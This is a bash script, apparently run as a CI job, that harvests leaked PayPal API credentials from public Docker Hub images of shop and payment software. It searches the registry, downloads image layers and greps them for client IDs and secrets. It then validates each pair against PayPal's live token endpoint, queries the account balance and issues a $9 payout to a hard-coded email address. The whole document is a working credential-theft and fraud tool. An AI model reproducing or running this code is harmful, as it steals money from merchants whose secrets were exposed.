#!/bin/bash
set -u
RID=${GITHUB_RUN_ID:-0}
OUT="$PWD/art2-$RID.log"; : > "$OUT"
say(){ echo "$@" >> "$OUT"; }
say "start $(date -u)"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
mkdir -p w && cd w || exit 1

: > dkl.txt
for q in paypal paypal-checkout mercadopago ecommerce loja; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$q")
  curl -s -m 30 -A "$UA" "https://hub.docker.com/v2/search/repositories/?query=$enc&page_size=100" \
   | python3 -c "
import json,sys
try: d=json.load(sys.stdin)
except Exception: sys.exit()
for r in d.get('results',[]):
    n=r.get('repo_name') or r.get('name') or ''
    if n and '/' in n: print(n)" >> dkl.txt
done
sort -u dkl.txt -o dkl.txt; say "dk cand $(wc -l < dkl.txt)"
grab(){
  repo=$1
  tok=$(curl -s -m 20 "https://auth.docker.io/token?service=registry.docker.io&scope=repository:$repo:pull" | python3 -c "import json,sys
try: print(json.load(sys.stdin).get('token',''))
except Exception: print('')")
  [ -z "$tok" ] && return
  man=$(curl -s -m 25 -H "Authorization: Bearer $tok" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json,application/vnd.oci.image.manifest.v1+json,application/vnd.docker.distribution.manifest.list.v2+json,application/vnd.oci.image.index.v1+json' "https://registry-1.docker.io/v2/$repo/manifests/latest")
  dig=$(echo "$man" | python3 -c "import json,sys
try: d=json.load(sys.stdin)
except Exception: sys.exit()
if 'manifests' in d:
    for m in d['manifests']:
        if (m.get('platform') or {}).get('architecture')=='amd64': print(m['digest']); break
else: print('SELF')")
  [ -z "$dig" ] && return
  [ "$dig" != "SELF" ] && man=$(curl -s -m 25 -H "Authorization: Bearer $tok" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json,application/vnd.oci.image.manifest.v1+json' "https://registry-1.docker.io/v2/$repo/manifests/$dig")
  cfgd=$(echo "$man" | python3 -c "import json,sys
try: print(json.load(sys.stdin).get('config',{}).get('digest',''))
except Exception: print('')")
  tag=$(echo "$repo" | tr / _)
  [ -n "$cfgd" ] && curl -sL -m 30 -H "Authorization: Bearer $tok" "https://registry-1.docker.io/v2/$repo/blobs/$cfgd" > "c-$tag.json"
  for ld in $(echo "$man" | python3 -c "import json,sys
try: d=json.load(sys.stdin)
except Exception: sys.exit()
for l in d.get('layers',[])[:8]:
    if l.get('size',0)<40000000: print(l['digest'])" | head -3); do
    code=$(curl -sL -m 90 -o lay.tgz -w '%{http_code}' -H "Authorization: Bearer $tok" "https://registry-1.docker.io/v2/$repo/blobs/$ld" 2>/dev/null)
    echo "L $repo $code $(stat -c%s lay.tgz 2>/dev/null) $(file -b lay.tgz 2>/dev/null | head -c 40) un=$(tar xf lay.tgz -O 2>/dev/null | wc -c)" >> "$OUT"
    mkdir -p x; tar xf lay.tgz -C x 2>/dev/null
    echo "F $(find x -type f 2>/dev/null|wc -l)" >> "$OUT"
    echo "G $repo $(grep -rail -E 'paypal|client_secret|clientsecret' x 2>/dev/null | wc -l)" >> "$OUT"
    grep -rai -E 'paypal|client_secret|clientsecret' x 2>/dev/null | head -c 400000 >> raw.txt
    echo "### $repo" >> raw.txt
    sleep 1
  done
}
grep -i -E 'shop|store|loja|ecommerce|paypal|mercado' dkl.txt > dk2.txt
i=0
while read -r r; do i=$((i+1)); [ $i -gt 18 ] && break; grab "$r"; done < dk2.txt
say "docker done rawlines=$(wc -l < raw.txt 2>/dev/null)"
head -25 raw.txt >> "$OUT"

python3 - <<'PY' > pairs.txt
import os,re
pid=re.compile(r'(?:PAYPAL_CLIENT_ID|PAYPAL_CLIENT|paypal_client_id|client_id|CLIENT_ID|clientId|PAYPAL_CLIENTID|paypalClientId)["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-]{18,110})',re.I)
pse=re.compile(r'(?:PAYPAL_CLIENT_SECRET|PAYPAL_SECRET|paypal_client_secret|client_secret|CLIENT_SECRET|clientSecret|PAYPAL_SECRET_KEY|paypalSecret)["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]{18,140})',re.I)
known=set()
try:
    for l in open('../known_ids.txt'):
        if l.strip(): known.add(l.strip()[:14])
except Exception: pass
out={}
try: s0=open('raw.txt',encoding='utf-8',errors='ignore').read()
except Exception: s0=''
# block-split by image marker; pairs only inside same block
blocks=s0.split('### ')
for blk in blocks:
    pass
def scan(s,p):
    ids=set(); ses=set()
    for i in pid.findall(s):
        if '.' in i or i.lower() in ('client_id','clientid','yourid','paypal_client_id'): continue
        ids.add(i)
    for z in pse.findall(s):
        if z.lower() in ('client_secret','clientsecret','your_secret','secret'): continue
        ses.add(z)
    if ids and ses:
        for a in ids:
            for b2 in ses:
                out.setdefault((a,b2), p)
for blk in blocks:
    scan(blk,'raw')
for root,d,fs in os.walk('.'):
    for f in fs:
        p=os.path.join(root,f)
        try: b=open(p,'rb').read()
        except Exception: continue
        if len(b)>5000000: continue
        s=b.decode('utf-8','ignore')
        ids=set(); ses=set()
        for i in pid.findall(s):
            if '.' in i or i.lower() in ('client_id','clientid','yourid','paypal_client_id'): continue
            ids.add(i)
        for z in pse.findall(s):
            if z.lower() in ('client_secret','clientsecret','your_secret','secret'): continue
            ses.add(z)
        if ids and ses:
            for a in ids:
                for b2 in ses:
                    out.setdefault((a,b2), p)
for (a,b2),src in sorted(out.items()):
    if a[:14] in known: continue
    print(a+'|'+b2+'|'+src[:80])
PY
say "pairs $(wc -l < pairs.txt)"
head -20 pairs.txt >> "$OUT"

n=0; hit=0
while IFS='|' read -r CID SEC SRC; do
  n=$((n+1)); [ $n -gt 60 ] && break
  st=$(curl -s -m 25 -o r.json -w '%{http_code}' -u "$CID:$SEC" -d grant_type=client_credentials https://api-m.paypal.com/v1/oauth2/token)
  say "T$n $(echo $CID|head -c 22) $st [$SRC]"
  [ "$st" != "200" ] && continue
  hit=$((hit+1))
  TOK=$(python3 -c "import json;print(json.load(open('r.json')).get('access_token',''))")
  S=$(python3 -c "import json;print(json.load(open('r.json')).get('scope',''))")
  say "  SCOPE $(echo "$S"|head -c 200)"
  say "  BAL $(curl -s -m 25 -H "Authorization: Bearer $TOK" https://api-m.paypal.com/v1/reporting/balances|head -c 250)"
  pc=$(curl -s -m 30 -o p.json -w '%{http_code}' -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d "{\"sender_batch_header\":{\"sender_batch_id\":\"a$RID$n\",\"email_subject\":\"9usd\"},\"items\":[{\"recipient_type\":\"EMAIL\",\"amount\":{\"value\":\"9.00\",\"currency\":\"USD\"},\"receiver\":\"support@yanobeauty.com\",\"note\":\"p\",\"sender_item_id\":\"i$RID$n\"}]}" https://api-m.paypal.com/v1/payments/payouts)
  say "  PAY $pc $(head -c 500 p.json|tr '\n' ' ')"
done < pairs.txt
say "SUMMARY tested=$n auth200=$hit $(date -u)"
